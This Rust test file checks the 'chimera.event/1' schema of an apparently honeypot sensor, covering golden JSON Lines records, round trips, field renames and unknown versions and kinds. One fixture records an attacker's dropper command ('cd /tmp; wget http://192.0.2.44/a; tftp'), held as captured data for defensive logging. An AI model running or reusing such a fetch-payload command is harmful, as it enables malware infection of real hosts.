//! Schema compatibility tests for `chimera.event/1` (#11): golden files, round trips, unknown versions and kinds.
//!
//! `tests/golden/<kind>.jsonl` holds, for every kind, the exact JSON Lines records that the Rust values built in
//! [`cases`] serialise to: every optional field present and absent, and every enumerated value. The tests check both
//! directions byte for byte, so renaming a field or an enumerated value, changing a default, or changing what is
//! omitted fails CI until the golden files are updated on purpose.
//!
//! The golden files are the wire contract agreed with the SIEM side (#8). Changing one is a wire-format change: it
//! needs the compatibility rules in `docs/EVENT_SCHEMA.md` (additive only within `chimera.event/1`) and the SIEM
//! side's agreement. Only then regenerate with `CHIMERA_BLESS_GOLDEN=1 cargo test -p chimera-event --test compat`
//! and review the diff. `CHIMERA_BLESS_SCHEMA` deliberately does not touch these files.
#![allow(clippy::unwrap_used)]

use std::collections::{BTreeMap, BTreeSet};
use std::net::{IpAddr, Ipv4Addr, Ipv6Addr};
use std::path::{Path, PathBuf};

use chimera_event::timestamp::parse_rfc3339;
use chimera_event::{
    AuthAttempt, CapturedText, CommandAttempt, CommandContext, EndReason, Endpoint, Environment,
    Event, EventBody, HttpBody, HttpHeader, HttpRequest, HttpSummary, KINDS, ParseError,
    PasswordCapture, PasswordMode, RawCapture, RejectReason, SensorHealth, SensorHeartbeat,
    SensorInfo, SessionEnd, SessionRejected, SessionStart, Signature, SignatureAlg, SshHandshake,
    SshStage, SshSummary, TelnetCommand, TelnetFingerprint, TelnetOption, Transport, json_schema,
};
use serde_json::Value;
use uuid::Uuid;

fn golden_dir() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("tests/golden")
}

fn golden_path(kind: &str) -> PathBuf {
    golden_dir().join(format!("{kind}.jsonl"))
}

fn sensor(environment: Environment, display_name: Option<&str>) -> SensorInfo {
    SensorInfo {
        sensor_id: "3f6c2a1e-8b4d-4e7a-9c15-2d8e6f0a7b93".into(),
        display_name: display_name.map(Into::into),
        deployment_id: "scs-lab".into(),
        environment,
        decoy: "telnet".into(),
        profile: "generic-router".into(),
        software: "chimera-sensor 0.1.0".into(),
    }
}

fn text(s: &str) -> CapturedText {
    CapturedText {
        text: s.into(),
        raw_b64: None,
        truncated: false,
    }
}

fn full_text(s: &str, raw_b64: &str) -> CapturedText {
    CapturedText {
        text: s.into(),
        raw_b64: Some(raw_b64.into()),
        truncated: true,
    }
}

fn raw(b64: &str, hmac: bool) -> RawCapture {
    RawCapture {
        b64: b64.into(),
        captured_bytes: 5,
        total_bytes: 9,
        sha256: if b64.is_empty() {
            String::new()
        } else {
            "0f".repeat(32)
        },
        hmac_sha256: hmac.then(|| "1e".repeat(32)),
        key_id: hmac.then(|| "scs-lab-2026-11".into()),
    }
}

fn password(mode: PasswordMode) -> PasswordCapture {
    PasswordCapture {
        mode,
        length: 6,
        value: (mode == PasswordMode::Plain).then(|| full_text("xc3\u{fffd}11", "eGPDtTEx")),
        hmac_sha256: (mode == PasswordMode::HmacSha256).then(|| "57".repeat(32)),
        key_id: (mode == PasswordMode::HmacSha256).then(|| "test-only-k1".into()),
        sha256: (mode == PasswordMode::Sha256).then(|| "cd".repeat(32)),
    }
}

fn session_end(reason: EndReason, full: bool) -> SessionEnd {
    SessionEnd {
        reason,
        duration_ms: 1250,
        bytes_in: 9,
        bytes_out: 120,
        auth_attempts: u32::from(full),
        raw_input: raw(if full { "aGVsbG8=" } else { "" }, full),
        telnet: full.then(|| TelnetFingerprint {
            options: [
                TelnetCommand::Will,
                TelnetCommand::Wont,
                TelnetCommand::Do,
                TelnetCommand::Dont,
                TelnetCommand::Sb,
            ]
            .into_iter()
            .map(|command| TelnetOption {
                command,
                option: 24,
            })
            .collect(),
            options_truncated: true,
        }),
        http: full.then_some(HttpSummary { requests: 2 }),
        ssh: None,
        events_dropped_oversized: None,
    }
}

/// Every golden record, as `(kind, Rust value)`, in file order. Values are fixed (no clock, no randomness).
fn cases() -> Vec<(&'static str, Event)> {
    let mut bodies: Vec<EventBody> = vec![EventBody::SessionStart(SessionStart {
        transport: Transport::Tcp,
    })];
    for (reason, suppressed, dropped) in [
        (RejectReason::GlobalLimit, 0, 0),
        (RejectReason::PerSourceLimit, 3, 0),
        (RejectReason::RateLimit, 0, 0),
        (RejectReason::EventBudget, 7, 41),
    ] {
        bodies.push(EventBody::SessionRejected(SessionRejected {
            reason,
            suppressed,
            events_dropped: dropped,
        }));
    }
    for (i, mode) in [
        PasswordMode::HmacSha256,
        PasswordMode::LengthOnly,
        PasswordMode::Plain,
        PasswordMode::Sha256,
    ]
    .into_iter()
    .enumerate()
    {
        bodies.push(EventBody::AuthAttempt(AuthAttempt {
            attempt: i as u32 + 1,
            method: "telnet_login".into(),
            username: if i == 0 {
                full_text("r\u{fffd}ot", "cv9vdA==")
            } else {
                text("root")
            },
            password: password(mode),
            success: i == 3,
        }));
    }
    for (i, reason) in [
        EndReason::ClientClosed,
        EndReason::IdleTimeout,
        EndReason::SessionTimeout,
        EndReason::MaxAttempts,
        EndReason::ByteLimit,
        EndReason::SensorShutdown,
        EndReason::IoError,
        EndReason::ProtocolError,
        EndReason::MaxRequests,
    ]
    .into_iter()
    .enumerate()
    {
        bodies.push(EventBody::SessionEnd(session_end(reason, i == 0)));
    }
    bodies.push(EventBody::HttpRequest(HttpRequest {
        request: 1,
        method: text("POST"),
        target: full_text("/cgi-bin/luci?q=\u{fffd}", "L2NnaS1iaW4vbHVjaT9xPf8="),
        version: text("HTTP/1.1"),
        headers: vec![
            HttpHeader {
                name: text("Host"),
                value: text("198.51.100.2:8080"),
                redacted: false,
            },
            HttpHeader {
                name: text("Authorization"),
                value: text(""),
                redacted: true,
            },
        ],
        headers_truncated: true,
        body: Some(HttpBody {
            declared_length: Some(29),
            b64: "dXNlcj1hZG1pbg==".into(),
            captured_bytes: 10,
            sha256: "ab".repeat(32),
            truncated: true,
            redacted: false,
        }),
        status: 401,
    }));
    bodies.push(EventBody::HttpRequest(HttpRequest {
        request: 2,
        method: text("GET"),
        target: text("/"),
        version: text("HTTP/1.0"),
        headers: vec![],
        headers_truncated: false,
        body: None,
        status: 404,
    }));
    // Records added after the first release go last, so every earlier record keeps its event_id, seq and bytes;
    // they are grouped with their kind below.
    // #86 (agreed, additive): a session.end reporting oversized drops.
    bodies.push(EventBody::SessionEnd(SessionEnd {
        events_dropped_oversized: std::num::NonZeroU32::new(2),
        ..session_end(EndReason::ClientClosed, false)
    }));
    // #123 (agreed, field rev 1; additive kind): sensor-wide health reports, every counter, then a single one.
    bodies.push(EventBody::SensorHealth(SensorHealth {
        events_dropped_queue_full: std::num::NonZeroU32::new(3),
        events_dropped_daily_cap: std::num::NonZeroU32::new(1),
        events_dropped_error: std::num::NonZeroU32::new(2),
        events_dropped_oversized_unreported: std::num::NonZeroU32::new(u32::MAX),
        events_dropped_budget: std::num::NonZeroU32::new(17),
    }));
    bodies.push(EventBody::SensorHealth(SensorHealth {
        events_dropped_oversized_unreported: std::num::NonZeroU32::new(1),
        ..SensorHealth::default()
    }));
    // #103 (agreed, field rev 1): command attempts with and without URLs and flags.
    bodies.push(EventBody::CommandAttempt(CommandAttempt {
        command: std::num::NonZeroU32::MIN,
        context: CommandContext::TelnetLogin,
        line: "enable".into(),
        truncated: false,
        urls: None,
        urls_truncated: false,
    }));
    bodies.push(EventBody::CommandAttempt(CommandAttempt {
        command: std::num::NonZeroU32::MAX,
        context: CommandContext::TelnetLogin,
        line: "cd /tmp; wget http://192.0.2.44/a; tftp \u{1b}x".into(),
        truncated: true,
        urls: Some(vec!["http://192.0.2.44/a".into()]),
        urls_truncated: true,
    }));
    // #22 phase 1 (agreed, rev 1): SSH handshakes at both stages, every optional field and flag, and the SSH
    // session summary. These records come from the SSH decoy (sensor.decoy "ssh").
    bodies.push(EventBody::SshHandshake(SshHandshake {
        stage: SshStage::Version,
        client_version: "SSH-2.0-Go".into(),
        client_version_truncated: false,
        hassh: None,
        hassh_algorithms: None,
        hassh_algorithms_truncated: false,
        server_host_key_algorithms: None,
        server_host_key_algorithms_truncated: false,
    }));
    bodies.push(EventBody::SshHandshake(SshHandshake {
        stage: SshStage::Kexinit,
        client_version: "SSH-2.0-libssh_0.9.6 \u{fffd}x".into(),
        client_version_truncated: true,
        hassh: Some("ec7378c1a92f5a8dde7e8b7a1ddf33d1".into()),
        hassh_algorithms: Some(
            "curve25519-sha256,diffie-hellman-group14-sha1;aes128-ctr;hmac-sha2-256;none".into(),
        ),
        hassh_algorithms_truncated: true,
        server_host_key_algorithms: Some("ssh-ed25519,rsa-sha2-256".into()),
        server_host_key_algorithms_truncated: true,
    }));
    bodies.push(EventBody::SshHandshake(SshHandshake {
        stage: SshStage::Kexinit,
        client_version: "SSH-2.0-OpenSSH_9.6".into(),
        client_version_truncated: false,
        hassh: Some("0f".repeat(16)),
        hassh_algorithms: Some("diffie-hellman-group1-sha1;aes128-cbc;hmac-sha1;none".into()),
        hassh_algorithms_truncated: false,
        server_host_key_algorithms: None,
        server_host_key_algorithms_truncated: false,
    }));
    bodies.push(EventBody::SessionEnd(SessionEnd {
        ssh: Some(SshSummary {
            kexinit_bytes: std::num::NonZeroU32::new(1392).unwrap(),
            publickey_offers: None,
            publickey_sha256: None,
            publickey_sha256_truncated: false,
        }),
        ..session_end(EndReason::ProtocolError, false)
    }));
    // #22 phase 2: SSH credentials (methods ssh_password and ssh_keyboard_interactive) and publickey offers (rev 2).
    for (i, method) in ["ssh_password", "ssh_keyboard_interactive"]
        .into_iter()
        .enumerate()
    {
        bodies.push(EventBody::AuthAttempt(AuthAttempt {
            attempt: i as u32 + 1,
            method: method.into(),
            username: text("root"),
            password: password(PasswordMode::HmacSha256),
            success: false,
        }));
    }
    bodies.push(EventBody::SessionEnd(SessionEnd {
        ssh: Some(SshSummary {
            kexinit_bytes: std::num::NonZeroU32::new(1392).unwrap(),
            publickey_offers: std::num::NonZeroU32::new(3),
            publickey_sha256: Some(vec!["0a".repeat(32), "f1".repeat(32)]),
            publickey_sha256_truncated: false,
        }),
        ..session_end(EndReason::MaxAttempts, false)
    }));
    bodies.push(EventBody::SessionEnd(SessionEnd {
        ssh: Some(SshSummary {
            kexinit_bytes: std::num::NonZeroU32::new(1500).unwrap(),
            publickey_offers: std::num::NonZeroU32::new(u32::MAX),
            publickey_sha256: Some((0..8).map(|n| format!("{n}{n}").repeat(32)).collect()),
            publickey_sha256_truncated: true,
        }),
        ..session_end(EndReason::ClientClosed, false)
    }));

    // #27 (agreed, field rev 1; additive kind): sensor-wide heartbeat, default and minimum period.
    bodies.push(EventBody::SensorHeartbeat(SensorHeartbeat {
        interval_secs: 3600,
    }));
    bodies.push(EventBody::SensorHeartbeat(SensorHeartbeat {
        interval_secs: 300,
    }));
    // #273 (agreed, SecureSeaHorseSIEM#55): additive session.end reason. Appended so earlier records keep their
    // event_id, seq and bytes. The SSH decoy emits this when a key-exchange start rate ends the session.
    bodies.push(EventBody::SessionEnd(SessionEnd {
        ssh: Some(SshSummary {
            kexinit_bytes: std::num::NonZeroU32::new(512).unwrap(),
            publickey_offers: None,
            publickey_sha256: None,
            publickey_sha256_truncated: false,
        }),
        ..session_end(EndReason::RateLimited, false)
    }));

    let ts = parse_rfc3339("2026-11-28T18:45:26.014Z").unwrap();
    let session = Uuid::parse_str("01a22379-f95c-710a-8918-45bbf10579c0").unwrap();
    let mut out = bodies
        .into_iter()
        .enumerate()
        .map(|(i, body)| {
            // Alternate the optional and enumerated envelope fields across records.
            let production = i % 2 == 1;
            let mut sensor = sensor(
                if production {
                    Environment::Production
                } else {
                    Environment::Lab
                },
                (i % 3 != 2).then_some("lab-sensor-01"),
            );
            if matches!(
                &body,
                EventBody::SshHandshake(_) | EventBody::SessionEnd(SessionEnd { ssh: Some(_), .. })
            ) || matches!(&body, EventBody::AuthAttempt(a) if a.method.starts_with("ssh_"))
            {
                "ssh".clone_into(&mut sensor.decoy);
            }
            let mut event = match body {
                // Sensor-wide: no connection and no decoy (#123).
                EventBody::SensorHealth(health) => {
                    Event::sensor_health("scs".into(), sensor, session, i as u32, health).unwrap()
                }
                EventBody::SensorHeartbeat(beat) => Event::sensor_heartbeat(
                    "scs".into(),
                    sensor,
                    session,
                    i as u32,
                    beat.interval_secs,
                )
                .unwrap(),
                body => Event::new(
                    "scs".into(),
                    sensor,
                    session,
                    i as u32,
                    Endpoint {
                        ip: if i % 4 == 3 {
                            IpAddr::V6(Ipv6Addr::new(0x2001, 0xdb8, 0, 0, 0, 0, 0, 7))
                        } else {
                            IpAddr::V4(Ipv4Addr::new(203, 0, 113, 7))
                        },
                        port: 51234,
                    },
                    Endpoint {
                        ip: IpAddr::V4(Ipv4Addr::new(198, 51, 100, 2)),
                        port: 2323,
                    },
                    body,
                )
                .unwrap(),
            };
            event.event_id =
                Uuid::parse_str(&format!("01a22379-f97e-70d0-aba1-66dd24317{i:03x}")).unwrap();
            event.ts = ts;
            // Format only: a well-formed but meaningless signature (these records are not signed).
            event.sig = production.then(|| Signature {
                alg: SignatureAlg::Ed25519,
                key_id: "test-only-k1".into(),
                value: "A".repeat(86),
            });
            let kind = KINDS.iter().copied().find(|k| *k == event.kind()).unwrap();
            (kind, event)
        })
        .collect::<Vec<_>>();
    // Stable: within a kind, records keep their order, so appended records come last in their file.
    out.sort_by_key(|(kind, _)| KINDS.iter().position(|k| k == kind));
    out
}

fn generated() -> BTreeMap<&'static str, String> {
    let mut files: BTreeMap<&'static str, String> =
        KINDS.iter().map(|k| (*k, String::new())).collect();
    for (kind, event) in cases() {
        let file = files.get_mut(kind).unwrap();
        file.push_str(&serde_json::to_string(&event).unwrap());
        file.push('\n');
    }
    files
}

fn read_golden(kind: &str) -> String {
    let path = golden_path(kind);
    std::fs::read_to_string(&path).unwrap_or_else(|e| panic!("{}: {e}", path.display()))
}

fn golden_lines() -> Vec<String> {
    KINDS
        .iter()
        .flat_map(|k| {
            read_golden(k)
                .lines()
                .map(str::to_owned)
                .collect::<Vec<_>>()
        })
        .collect()
}

#[test]
fn serialising_the_rust_values_gives_the_golden_files_byte_for_byte() {
    let generated = generated();
    if std::env::var_os("CHIMERA_BLESS_GOLDEN").is_some() {
        for (kind, text) in &generated {
            std::fs::write(golden_path(kind), text).unwrap();
        }
    }
    for (kind, text) in &generated {
        assert_eq!(
            &read_golden(kind),
            text,
            "tests/golden/{kind}.jsonl differs from the serialised Rust values: this is a wire-format change \
             (see the module documentation before regenerating with CHIMERA_BLESS_GOLDEN=1)"
        );
    }
}

#[test]
fn golden_records_parse_to_the_rust_values() {
    let mut cases = cases().into_iter();
    for kind in KINDS {
        for line in read_golden(kind).lines() {
            let (case_kind, expected) = cases.next().expect("more golden records than cases");
            assert_eq!(case_kind, *kind);
            let parsed = Event::from_json(line).unwrap_or_else(|e| panic!("{kind}: {e}\n{line}"));
            assert_eq!(parsed, expected, "{line}");
            // And back again, byte for byte.
            assert_eq!(serde_json::to_string(&parsed).unwrap(), line);
        }
    }
    assert!(cases.next().is_none(), "fewer golden records than cases");
}

#[test]
fn there_is_a_golden_file_for_every_kind_and_no_other() {
    let mut on_disk = BTreeSet::new();
    for entry in std::fs::read_dir(golden_dir()).unwrap() {
        let name = entry.unwrap().file_name().into_string().unwrap();
        on_disk.insert(name.strip_suffix(".jsonl").unwrap_or(&name).to_owned());
    }
    let kinds: BTreeSet<String> = KINDS.iter().map(|k| (*k).to_owned()).collect();
    assert_eq!(on_disk, kinds);
    for kind in KINDS {
        assert!(!read_golden(kind).is_empty(), "{kind}");
    }
}

fn collect_schema(value: &Value, properties: &mut BTreeSet<String>, values: &mut BTreeSet<String>) {
    match value {
        Value::Object(map) => {
            if let Some(Value::Object(props)) = map.get("properties") {
                properties.extend(props.keys().cloned());
            }
            if let Some(Value::String(c)) = map.get("const") {
                values.insert(c.clone());
            }
            if let Some(Value::Array(e)) = map.get("enum") {
                values.extend(e.iter().filter_map(|v| v.as_str().map(str::to_owned)));
            }
            map.values()
                .for_each(|v| collect_schema(v, properties, values));
        }
        Value::Array(items) => items
            .iter()
            .for_each(|v| collect_schema(v, properties, values)),
        _ => {}
    }
}

fn collect_record(value: &Value, keys: &mut BTreeSet<String>, strings: &mut BTreeSet<String>) {
    match value {
        Value::Object(map) => {
            for (k, v) in map {
                keys.insert(k.clone());
                collect_record(v, keys, strings);
            }
        }
        Value::Array(items) => items.iter().for_each(|v| collect_record(v, keys, strings)),
        Value::String(s) => {
            strings.insert(s.clone());
        }
        _ => {}
    }
}

/// Every field and every enumerated value in the published schema appears in some golden record, so a rename of
/// any of them changes a golden file. A field added to the types without a golden record fails here.
#[test]
fn golden_records_cover_every_schema_field_and_enumerated_value() {
    let (mut properties, mut values) = (BTreeSet::new(), BTreeSet::new());
    collect_schema(&json_schema(), &mut properties, &mut values);
    let (mut keys, mut strings) = (BTreeSet::new(), BTreeSet::new());
    for line in golden_lines() {
        collect_record(
            &serde_json::from_str(&line).unwrap(),
            &mut keys,
            &mut strings,
        );
    }
    let missing_fields: Vec<_> = properties.difference(&keys).collect();
    assert!(
        missing_fields.is_empty(),
        "fields without a golden record: {missing_fields:?}"
    );
    let missing_values: Vec<_> = values.difference(&strings).collect();
    assert!(
        missing_values.is_empty(),
        "values without a golden record: {missing_values:?}"
    );
}

/// Every object member of a JSON value, as (pointer to the containing object, member name).
fn members(value: &Value, path: String, out: &mut Vec<(String, String)>) {
    match value {
        Value::Object(map) => {
            for (k, v) in map {
                out.push((path.clone(), k.clone()));
                members(v, format!("{path}/{k}"), out);
            }
        }
        Value::Array(items) => {
            for (i, v) in items.iter().enumerate() {
                members(v, format!("{path}/{i}"), out);
            }
        }
        _ => {}
    }
}

/// What a field rename on the producer side looks like to this reader: renaming any member of any golden record
/// either makes the record invalid or changes what is read (so the round trip no longer gives the golden bytes).
#[test]
fn renaming_any_field_is_detected() {
    let mut checked = 0;
    for line in golden_lines() {
        let original: Value = serde_json::from_str(&line).unwrap();
        let mut list = Vec::new();
        members(&original, String::new(), &mut list);
        for (path, key) in list {
            let mut renamed = original.clone();
            let object = if path.is_empty() {
                &mut renamed
            } else {
                renamed.pointer_mut(&path).unwrap()
            }
            .as_object_mut()
            .unwrap();
            let v = object.remove(&key).unwrap();
            object.insert(format!("{key}_renamed"), v);
            let renamed_line = serde_json::to_string(&renamed).unwrap();
            match Event::from_json(&renamed_line) {
                Err(_) => {}
                Ok(event) => assert_ne!(
                    serde_json::to_string(&event).unwrap(),
                    line,
                    "renaming {path}/{key} went unnoticed"
                ),
            }
            checked += 1;
        }
    }
    assert!(checked > 300, "{checked}");
}

/// A record of another major version is reported as such whatever its body looks like, so consumers can count and
/// skip it rather than treat it as corrupt.
#[test]
fn unknown_major_versions_are_rejected_as_unsupported_whatever_the_body() {
    for line in [
        r#"{"schema":"chimera.event/2"}"#,
        r#"{"schema":"chimera.event/2","kind":"session.start","data":42,"new_required":true}"#,
        r#"{"schema":"chimera.event/10","event_id":"x"}"#,
        r#"{"schema":"other/1"}"#,
    ] {
        assert!(
            matches!(
                Event::from_json(line),
                Err(ParseError::UnsupportedSchema(_))
            ),
            "{line}"
        );
    }
    // A golden record with only the version changed.
    let line = golden_lines()[0].replacen("chimera.event/1", "chimera.event/2", 1);
    assert!(matches!(
        Event::from_json(&line),
        Err(ParseError::UnsupportedSchema(s)) if s == "chimera.event/2"
    ));
}

/// A `chimera.event/1` record of a kind this version does not know is skippable whatever its `data`, while a known
/// kind with a broken body is invalid.
#[test]
fn unknown_kinds_are_skippable_whatever_the_data() {
    let base: Value = serde_json::from_str(&golden_lines()[0]).unwrap();
    for (kind, data) in [
        ("auth.success", serde_json::json!({"attempt": 1})),
        ("file.download", serde_json::json!("not an object")),
        ("session.start.v2", Value::Null),
    ] {
        let mut v = base.clone();
        v["kind"] = kind.into();
        v["data"] = data;
        let line = serde_json::to_string(&v).unwrap();
        assert!(
            matches!(Event::from_json(&line), Err(ParseError::UnknownKind(k)) if k == kind),
            "{line}"
        );
    }
    let mut broken = base;
    broken["data"] = serde_json::json!({"transport": "carrier-pigeon"});
    assert!(matches!(
        Event::from_json(&serde_json::to_string(&broken).unwrap()),
        Err(ParseError::Invalid(_))
    ));
}

/// Additive changes within the major version: unknown members anywhere are tolerated and dropped on reading.
#[test]
fn unknown_members_in_every_object_are_tolerated() {
    for line in golden_lines() {
        let original: Value = serde_json::from_str(&line).unwrap();
        let mut list = Vec::new();
        members(&original, String::new(), &mut list);
        let objects: BTreeSet<String> = list.into_iter().map(|(p, _)| p).collect();
        let mut extended = original.clone();
        for path in &objects {
            let target = if path.is_empty() {
                &mut extended
            } else {
                extended.pointer_mut(path).unwrap()
            };
            target
                .as_object_mut()
                .unwrap()
                .insert("x_future".into(), serde_json::json!({"n": 1}));
        }
        let event = Event::from_json(&serde_json::to_string(&extended).unwrap())
            .unwrap_or_else(|e| panic!("{e}\n{extended}"));
        assert_eq!(serde_json::to_string(&event).unwrap(), line);
    }
}
